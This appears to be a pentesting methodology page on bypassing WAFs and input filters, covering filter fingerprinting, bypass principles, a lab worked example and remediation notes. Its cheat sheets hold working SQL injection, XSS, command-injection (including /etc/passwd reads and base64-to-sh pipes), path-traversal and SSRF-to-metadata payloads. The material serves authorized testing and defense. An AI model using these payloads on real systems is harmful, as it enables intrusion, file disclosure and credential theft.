# WAF and Filter Bypass — A Methodology

> **Level:** Practitioner → Research · **Applies to:** SQLi, XSS, command injection, LFI, SSRF, SSTI, deserialization, uploads, traversal · **CWE-693 (Protection Mechanism Failure) / the underlying bug's CWE**

---

## TL;DR

A WAF is a pattern-matching reverse proxy (or an agent) sitting in front of an application. It fails for the same reasons a denylist always fails: **it parses the request differently than the backend, misses synonyms, normalizes differently, or doesn't understand the context.** Bypass is not a list of magic strings; it is the loop:

```
find where the filter sits → characterize what it matches → find a representation or
syntax the backend accepts but the filter does not → confirm the primitive still fires
```

Never escalate to bypasses until you have a working (blocked) primitive and know **exactly** what blocked it. And never forget: the WAF is a layer; the bug underneath is the finding.

---

## 1. What a WAF actually is

| Type | Where it runs | Typical behavior |
|---|---|---|
| **Reverse-proxy WAF** | Cloud (Cloudflare, AWS WAF, Akamai, Imperva, Fastly) or on-prem (ModSecurity/CRS, F5 ASM) | Inspects HTTP request; blocks/challenges/logs by signature or anomaly score |
| **App-embedded WAF** | Library/middleware in the app | May parse JSON/body after app parsing, or before |
| **RASP/agent** | Inside runtime | Hooks dangerous functions (less common in bounty) |
| **Origin ACL** | Front-end proxy only | Blocks paths/methods; backend bypassable via normalization/smuggling |

Key facts that produce bypasses:

1. **It is a parser with a different grammar.** It sees raw bytes or one decoded form; the app may decode more, parse JSON/form/multipart differently, or use HTTP/2.
2. **Signatures are patterns, not understanding.** `UNION SELECT` is a pattern; `UNION/**/SELECT` is semantically identical to MySQL.
3. **It has inspection limits.** Body size, JSON depth, parameter count, multipart parts, header count, chunked bodies, nested JSON. (Respect limits — don't try to DoS it.)
4. **It may trust the wrong layer.** E.g., checks form data but the backend accepts JSON; checks query but app merges body and query; checks `Host` but app uses `X-Forwarded-Host`.
5. **Rules have paranoia levels.** A low paranoia CRS config blocks obvious payloads and misses obfuscation; high paranoia blocks more legitimate traffic and causes false positives.
6. **It is stateless per request.** Stored/second-order payloads don't trigger when they fire later.

### WAF vs application filter

You need to know which one blocked you:

| Clue | WAF | Application filter |
|---|---|---|
| Response page | Vendor block page (403/406/429, reference ID, "Access denied") | App error, validation message, or redirect |
| Headers | `cf-ray`, `x-sucuri-id`, `server: awselb`, `x-cache`, `x-amzn-errortype` | Normal app headers |
| Behavior | Blocks across endpoints with the same payload | Blocks only in a specific field/format |
| HTTP fingerprint | `wafw00f`, `whatweb`, `nuclei -t waf` detection templates | Source review / probing |

Fingerprint (authorized target only):

```bash
wafw00f "https://$TARGET"
whatweb -a 3 "https://$TARGET"
curl -skI "https://$TARGET/?x=%3Cscript%3Ealert(1)%3C/script%3E" | sed -n '1,25p'
```

---

## 2. Characterize the filter before bypassing it

Send **small paired probes** and record status, body length, body difference, and timing. One variable per request.

| Probe | Question answered |
|---|---|
| Benign keyword (`SELECT`, `<script>`, `../`) in one parameter | Is it blocked literally? |
| Same keyword, different case (`SeLeCt`, `<ScRiPt>`) | Case-insensitive match? |
| Keyword split by comments (`UN/**/ION`, `SEL/**/ECT`) | Comment stripping? |
| Keyword URL-encoded once / twice / Unicode-escaped | Does the filter decode? How many times? |
| Keyword in different parameter (path, header, body) | Which sources are inspected? |
| Same payload as JSON vs form vs multipart vs query | Content-Type handling differences? |
| Long benign prefix / suffix | Length limit / truncation? |
| Duplicate parameters (`a=1&a=PAYLOAD`), first vs last | Parameter pollution opportunity? |
| Method switch (`POST`, `PUT`, `PATCH`, `OPTIONS`) | Method-dependent inspection? |
| Whitespace variants (tab, newline, `/**/`, `+`, `%0b`) | Whitespace tokenizer gaps? |
| Block vs silent strip | Does the payload reach the app (error/reflection) or never arrive? |

**Negative control:** a random string of similar length should pass. If it's blocked, you are hitting a size/rate/other rule, not a signature.

> Keep volume low. WAFs rate-limit and auto-ban. Use a few deliberate requests, then think. Automated fuzzing of WAF bypasses on production is noisy and often out of scope.

---

## 3. The eight bypass principles

Everything is a variation of these. Learn the principle; the payload follows.

### 3.1 Case and trivial syntax variance

- SQL is case-insensitive for keywords: `uNiOn SeLeCt`, `oR`.
- HTML tag/attribute names are case-insensitive: `<ScRiPt>`, `<IMG>`.
- PHP function names are case-insensitive: `SYSTEM()`, `SyStEm()`.
- HTTP header names are case-insensitive; method names are case-sensitive in some frameworks.

### 3.2 Comments and alternate whitespace

- SQL: `/**/`, `-- `, `#`, newline, tab, `%0b`, `%0c`, versioned comments `/*!50000SELECT*/`.
- Shell: `${IFS}`, `$IFS`, `$@`, `${@}`, tabs, newlines, `<>`.
- HTML/JS: `/**/` in JS strings, `<!-- -->`, newlines in attributes (not valid in all contexts).
- HTTP: obs-fold, multiple spaces, tabs between header name and value (backend-specific).

### 3.3 Encoding layers and double encoding

| Encoding | Example (`<` or `'`) | Decoded by |
|---|---|---|
| URL | `%3C`, `%27` | Web server/app |
| Double URL | `%253C`, `%2527` | App decodes twice, or proxy + app |
| HTML entities | `&lt;`, `&#60;`, `&#x3c;` | Browser (in HTML context) |
| JS escapes | `\x3c`, `\u003c` | JS engine (in JS context) |
| JSON Unicode | `\u003c`, `\u0027` | JSON parser |
| Unicode/NFKC | `＜` U+FF1C, `＇` U+FF07 | Normalizer |
| Hex (SQL) | `0x61646d696e` | SQL engine |
| Base64 | `J3N5c3RlbS...` | Application code |
| CSS escapes | `\3c`, `\00003c` | CSS parser (old/edge) |

Double encoding works only when two layers decode: e.g., proxy decodes once for inspection, app decodes again for use. Always verify what actually arrives at the sink (error messages, reflections, callback).

### 3.4 Semantic equivalents

The filter blocks one spelling; the interpreter understands several.

| Blocked | Equivalent (context-dependent) |
|---|---|
| `OR` / `AND` | `\|\|`, `&&`, `XOR`, `BETWEEN`, `IN` |
| `=` | `LIKE`, `REGEXP`, `IS`, `<>`, `!=`, `BETWEEN` |
| space | `/**/`, `+`, `%09`, `%0a`, `()`, `$IFS` |
| `,` (SQL) | `LIMIT n OFFSET m`, `SUBSTRING(x FROM 1 FOR 1)`, `JOIN`, `CASE` |
| `SLEEP(5)` | `BENCHMARK(N,MD5('a'))`, heavy query, `WAITFOR DELAY`, `pg_sleep` |
| `SUBSTRING` | `MID`, `SUBSTR`, `LEFT`, `RIGHT`, `LIKE 'a%'` |
| `SELECT` | `TABLE` (MySQL 8: `TABLE t`), `VALUES` (in some contexts), `UNION TABLE` |
| `script` | `<img>`, `<svg>`, `<details>`, `<video>`, custom tags (XSS) |
| `alert` | `prompt`, `confirm`, `top['al'+'ert']`, `window[...]` |
| `../` | `..%2f`, `....//`, `.%2e/`, `..\\`, wrappers |
| `http://169.254.169.254` | decimal/octal/hex IP, IPv6-mapped, DNS name, redirect |
| `system` | `exec`, `shell_exec`, `passthru`, `popen`, `proc_open`, backticks (PHP) |

### 3.5 Concatenation and tokenization

- SQL: `CONCAT(CHAR(97),CHAR(100),CHAR(109),CHAR(105),CHAR(110))`, `0x61646d696e`, `'ad' 'min'` (MySQL adjacent strings).
- XSS: `ja\u0076ascript:`, `eval('al'+'ert(1)')`, HTML entities inside attributes.
- Shell: `cat</etc/passwd` (no space), `{cat,/etc/passwd}`, `c'a't /etc/passwd`, `base64 -d<<<...|sh`.
- LFI: `php://filter/convert.base64-decode/resource=...`.

### 3.6 HTTP-layer differentials

The most reliable bypasses are often not in the payload at all:

| Technique | How it helps |
|---|---|
| **Content-Type switch** | WAF inspects form fields; backend accepts JSON (or vice versa) |
| **Multipart instead of form** | Multipart body parsing gaps; file content vs filename inspection |
| **Duplicate parameters** | `?a=1&a=payload`: proxy takes first, app takes last (or the framework uses a specific one) |
| **Duplicate JSON keys** | `{"role":"user","role":"admin"}`: validator vs parser choose different keys |
| **Chunked body** | WAF may not reassemble or may inspect a decoded variant |
| **HTTP/2** | Header pseudo-headers, request weight, lowercasing of header names; downgrade differences |
| **Method override** | `X-HTTP-Method-Override`, `_method`, `X-Method-Override` — authz/checks applied to POST, action is PUT/DELETE |
| **Path normalization** | `/admin`, `/admin/`, `/ADMIN`, `//admin`, `/./admin`, `/foo/../admin`, `/%2e/admin` — proxy vs router disagree |
| **Header trust** | `X-Forwarded-Host`, `X-Forwarded-For`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Scheme`, custom headers |
| **Absolute-form request target** | `GET https://host/path HTTP/1.1` routing to a different vhost/backend |
| **Parameter in path/header/cookie** | WAF only checks query/body; app reads all |

Details: [vulns/16-request-smuggling.md](../vulns/16-request-smuggling.md), [vulns/17-cache-poisoning-deception.md](../vulns/17-cache-poisoning-deception.md), [vulns/18-host-header-open-redirect-crlf.md](../vulns/18-host-header-open-redirect-crlf.md).

### 3.7 Context switching

The same characters mean different things at different sinks. If the filter blocks `'` in JSON but the app later renders the value in HTML, the XSS payload doesn't need a quote. If the DB sink is numeric, no quote is needed for SQLi. Use the [context table](../docs/02-injection-primer.md#2-context-taxonomy) to find the minimum syntax.

### 3.8 Second-order and delayed execution

Request-time inspection cannot see a payload that is assembled or executed later:

- Stored SQLi in a username, later concatenated into an admin report.
- Stored XSS delivered to an admin (blind XSS).
- Uploaded file scanned at upload, executed later via LFI.
- Webhook payload stored then passed to a shell/PDF renderer.
- Deserialization of a cookie that was set earlier (possibly from another endpoint).

Test the **storage endpoint** and the **trigger endpoint** separately; filters may differ.

---

## 4. Per-context cheat sheets

These are reminders; the full detail lives in each vulnerability page.

### 4.1 SQL

```sql
-- keywords split / case / comments
uNiOn SeLeCt 1,2,3
UN/**/ION SEL/**/ECT 1,2,3
/*!50000UNION*/ /*!50000SELECT*/ 1,2,3

-- no spaces
UNION/**/SELECT/**/1,2,3
UNION(SELECT(1),2,3)          -- dialect-dependent

-- no quotes
0x61646d696e
CHAR(97,100,109,105,110)
CONCAT(CHAR(97),CHAR(100))

-- no equals
SUBSTRING(database(),1,1) LIKE 'a'
SUBSTRING(database(),1,1) BETWEEN 0x61 AND 0x61

-- no commas
SUBSTRING(database() FROM 1 FOR 1)
LIMIT 1 OFFSET 1
```

See [payloads/sqli.md](../payloads/sqli.md) and [vulns/01-sql-injection.md](../vulns/01-sql-injection.md#7-bypass-matrix).

### 4.2 XSS

| Filter blocks | Alternatives |
|---|---|
| `<script` | `<img src=x onerror=...>`, `<svg onload=...>`, `<details open ontoggle=...>`, `<video><source onerror=...>` |
| `onerror` | `onload`, `onfocus` + `autofocus`, `onanimationstart`, `ontoggle` |
| `alert(` | `confirm(1)`, `prompt(1)`, `window['al'+'ert'] (1)`, `top['al'+'ert'] (1)` |
| quotes | unquoted attributes, HTML entities, backticks (JS context) |
| `(` `)` | `throw 1`, tagged templates (`` onerror=eval`alert(1)` ``), or `onerror=eval(atob('...'))`; which works depends on the injection context |
| `javascript:` | URL entity encoding (`java&#x73;cript:`), whitespace/control chars (`java\tscript:`), `data:text/html` on navigation sinks |
| `..` / `src` | `srcdoc`, `iframe data:`, `<object data=>`, `<embed src=>`, `<base href=>` |
| keyword `script` | `<scr<script>ipt>` if filter removes once (recursive-removal bug) |

See [vulns/03-xss.md](../vulns/03-xss.md) and [bypass/02-csp-bypass.md](02-csp-bypass.md).

### 4.3 Command injection

```text
; id                    | id                     || id
&& id                   & id                   %0a id
$(id)                   `id`                   ${IFS}id
cat${IFS}/etc/passwd    cat</etc/passwd        {cat,/etc/passwd}
c'a't /etc/passwd       cat$@/etc/passwd
echo aWQ= | base64 -d | sh
printf '\x69\x64' | sh
```

Windows: `& whoami`, `| whoami`, `|| whoami`, `%0a`, PowerShell `;`, `$(...)`.

See [payloads/command-injection.md](../payloads/command-injection.md), [vulns/09-command-injection.md](../vulns/09-command-injection.md).

### 4.4 LFI / traversal

```text
../../../../etc/passwd
..%2f..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f
....//....//....//etc/passwd          (after one ../ removal)
..%252f..%252f                        (double decode)
..\..\..\..\windows\win.ini           (Windows)
..%5c..%5c..%5c..%5cwindows%5cwin.ini
/etc/passwd%00                        (old PHP < 5.3.4, legacy)
php://filter/convert.base64-encode/resource=index.php
```

### 4.5 SSRF

```text
http://127.0.0.1/           http://2130706433/
http://0x7f000001/          http://0177.0.0.1/
http://127.1/               http://0/
http://[::1]/               http://[::ffff:127.0.0.1]/
http://127.0.0.1.nip.io/    (own/lab DNS only unless authorized)
http://$COLLAB@127.0.0.1/   http://127.0.0.1:80@$COLLAB/
http://$COLLAB#@127.0.0.1/  https://$COLLAB/redirect?to=http://169.254.169.254/
```

### 4.6 SSTI / deserialization / upload

- SSTI: alternate delimiters, encoding, string concatenation (`{{'7'*'7'}}`), attribute access forms, engine-specific bypasses — [payloads/ssti.md](../payloads/ssti.md).
- Deserialization: base64/gzip/UTF-16 wrappers, different gadget chains, format switches (JSON↔XML), signature stripping — [payloads/deserialization.md](../payloads/deserialization.md).
- Upload: extension, MIME, magic bytes, `.htaccess`/`.user.ini`/`web.config`, polyglots — [vulns/11-file-upload.md](../vulns/11-file-upload.md).

---

## 5. WAF product notes (general behavior)

Treat these as **hypotheses to test**, not guarantees. Vendors update rules constantly.

| Product | Architecture | Things testers commonly observe |
|---|---|---|
| **Cloudflare** | Cloud proxy; managed rules + OWASP-like rules; JS challenge/bot management | Strong normalization and body-size rules; JSON bodies inspected; challenges may appear as 403/1020/1015 pages. Content-Type and HTTP/2 behavior matter. |
| **ModSecurity + OWASP CRS** | On-prem/embedded; libmodsecurity; paranoia levels 1–4 | CRS relies on transformations (`t:urlDecodeUni`, `t:htmlEntityDecode`, `t:removeComments`, `t:compressWhitespace`) and anomaly scoring. Gaps often in parsers (multipart, JSON, nested, HTTP/2) and incomplete transformations. |
| **AWS WAF** | Regional/CloudFront; rules on body/query/headers; size inspection limits | Checks specific body sizes/JSON paths; expects correct `Content-Type`; `X-Forwarded-For`/headers-based custom rules; origin-facing bypass if backend reachable. |
| **Akamai / Imperva / F5** | CDN/WAF appliances; signature + behavioral | Normalization differences, JSON/XML parser gaps, path normalization, bot challenges; custom rule exceptions can create bypasses. |
| **App-level filters** | `str_replace`, regex, allowlists | Recursive-removal bugs (`selselectect`), wrong context (`htmlspecialchars` without quotes), Unicode/normalization bugs, type juggling. |

**Rule:** never copy a "Cloudflare bypass" payload without characterizing the specific target. Vendors and rulesets differ. Confirm the primitive still fires after the bypass.

---

## 6. Workflow — a worked example

Target: lab search page `GET /search?q=`; `' OR 1=1-- -` returns the WAF block page.

1. **Confirm the block is the WAF:** response is 403 with vendor headers and a reference ID. `q=hello` → 200. Negative control `q='abc` → 200 or 500 depending on app error handling (not necessarily a WAF block).
2. **Characterize:**
   - `q=UNION` → 403 and `q=union` → 403, indicating case-insensitive keyword matching.
   - `q=UNION%20SELECT` → 403, while `q=UNION/**/SELECT` → 200; the blocked keyword is no longer a contiguous token, and the app's behavior differs from the benign baseline (error, reflection, or empty result).
   - `q='/**/OR/**/1=1-- -` → 200 if the comment-split keywords reach the SQL parser; confirm with a boolean pair vs `1=2`.
3. **Verify the oracle:** true/false pair with comments; if true returns all rows and false returns none, the bypass works.
4. **Check the minimal payload:** `q='OR/**/1=1-- -` — no spaces, mixed case.
5. **Continue exploitation** (UNION columns etc.) using the same style.
6. **If the WAF also blocks quotes:** use numeric context or hex/CHAR equivalents; if UNION blocked, try error/boolean/time.
7. **Document the blocker and the working variant:** "WAF (Cloudflare) blocked literal `OR`/`UNION` with spaces; inline comments `/**/` and mixed case bypassed keyword matching while the MySQL backend executed the query."

---

## 7. When bypass fails

Try these in order before declaring it blocked:

1. **Different vector** — another parameter, another endpoint, an API version, a JSON variant, a mobile/partner route.
2. **Second-order** — store now, trigger later in a different component.
3. **Different location** — headers, cookies, path segments, multipart filename, JSON keys, GraphQL variables.
4. **Different method / content type** — `POST` instead of `GET`; `PUT`; JSON instead of form; multipart instead of urlencoded.
5. **Direct-to-origin** — only if the origin IP/host is explicitly in scope; otherwise out of scope (and note it).
6. **Source review** — if you have code, find the exact filter and construct around it.
7. **Client-side only** — some bugs (DOM XSS, postMessage, CORS) never touch the WAF.
8. **Browser/parser level** — mXSS, mutation, charset, encoding (see [bypass/01-encoding-and-parsers.md](01-encoding-and-parsers.md)).
9. **Stop** — if you cannot bypass after principled attempts, report the blocked primitive as a hardening observation and move on. Not every finding needs to be exploited.

---

## 8. Tooling

| Tool | Use | Cautions |
|---|---|---|
| `wafw00f` | Fingerprint WAF | Inaccurate for some clouds |
| Burp Scanner | Finds issues + flags WAF responses | Noisy; rate-limit |
| Burp Repeater / Comparer | Manual probes, diffing responses | Best for characterization |
| `ffuf` | Parameter discovery, fuzzing with encoders (`-enc`) | Rate limit; filter baseline size |
| `nuclei` | WAF detection and known exposure checks | Keep templates updated; avoid aggressive templates |
| Custom Python | Precise encoding/delay/oracle logic | Keep logs |
| Browser devtools | Context, CSP, DOM XSS | — |

Example `ffuf` with an encoder (authorized scope only):

```bash
ffuf -u "https://$TARGET/search?q=FUZZ" \
  -w probes.txt \
  -enc url \
  -H "User-Agent: authorized-test" \
  -rate 5 -t 2 -ac -c
```

---

## 9. Defensive notes (for remediation sections)

- **WAF is a mitigation, not a fix.** The vulnerable query/sink must be fixed (parameterization, output encoding, etc.).
- **Tune positive security:** schemas/allowlists where possible; validate types, lengths, formats.
- **Canonicalize consistently:** decode once at the boundary using the same rules as the backend; reject ambiguous encodings; enforce one charset.
- **Inspect what the backend parses:** JSON bodies, multipart, HTTP/2, duplicate parameters, headers — and define the duplicate/conflict policy.
- **CRS tuning:** paranoia level appropriate to exposure; enable body/JSON processors; monitor anomalies; be aware of transformation gaps.
- **Monitor and rate-limit** instead of only blocking; log blocked payloads for detection.
- **Test with OWASP ZAP/Burp + unit tests** for sanitizers and queries; don't rely on WAF rules in CI.

---

## 10. Checklist

- [ ] Confirmed which component blocked the request (WAF vs app vs proxy ACL)
- [ ] Fingerprinted the WAF/product and ruleset behavior (block page, headers, normalization)
- [ ] Recorded baseline + negative control
- [ ] Characterized: keywords, case, comments, encoding, whitespace, length, content types, methods, parameter pollution
- [ ] Found at least one semantic bypass or established that it is blocked
- [ ] Verified the **underlying primitive** still fires (not just "request returned 200")
- [ ] Stored/second-order variants tested when request-time filters blocked
- [ ] Volume kept low; no rate-limit/DoS triggers
- [ ] Evidence includes blocked request + bypassed request + primitive confirmation
- [ ] Finding explains the root cause and the real fix, not only the bypass string

---

## 11. References

- [docs/02-injection-primer.md](../docs/02-injection-primer.md) — contexts, encodings, parser differentials
- [bypass/01-encoding-and-parsers.md](01-encoding-and-parsers.md) — encoding deep dive
- [vulns/01-sql-injection.md](../vulns/01-sql-injection.md) · [vulns/03-xss.md](../vulns/03-xss.md) · [vulns/09-command-injection.md](../vulns/09-command-injection.md) · [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md) · [vulns/06-ssrf.md](../vulns/06-ssrf.md)
- OWASP ModSecurity Core Rule Set documentation (paranoia levels, transformations)
- PortSwigger Research: "WAF bypass" and parser-differential writeups
- Vendor WAF docs (Cloudflare, AWS WAF, Akamai, Imperva)

**Next:** [bypass/01 — Encoding and parsers](01-encoding-and-parsers.md) · [bypass/02 — CSP bypass](02-csp-bypass.md) · [bypass/03 — Auth logic bypass](03-auth-logic-bypass.md)
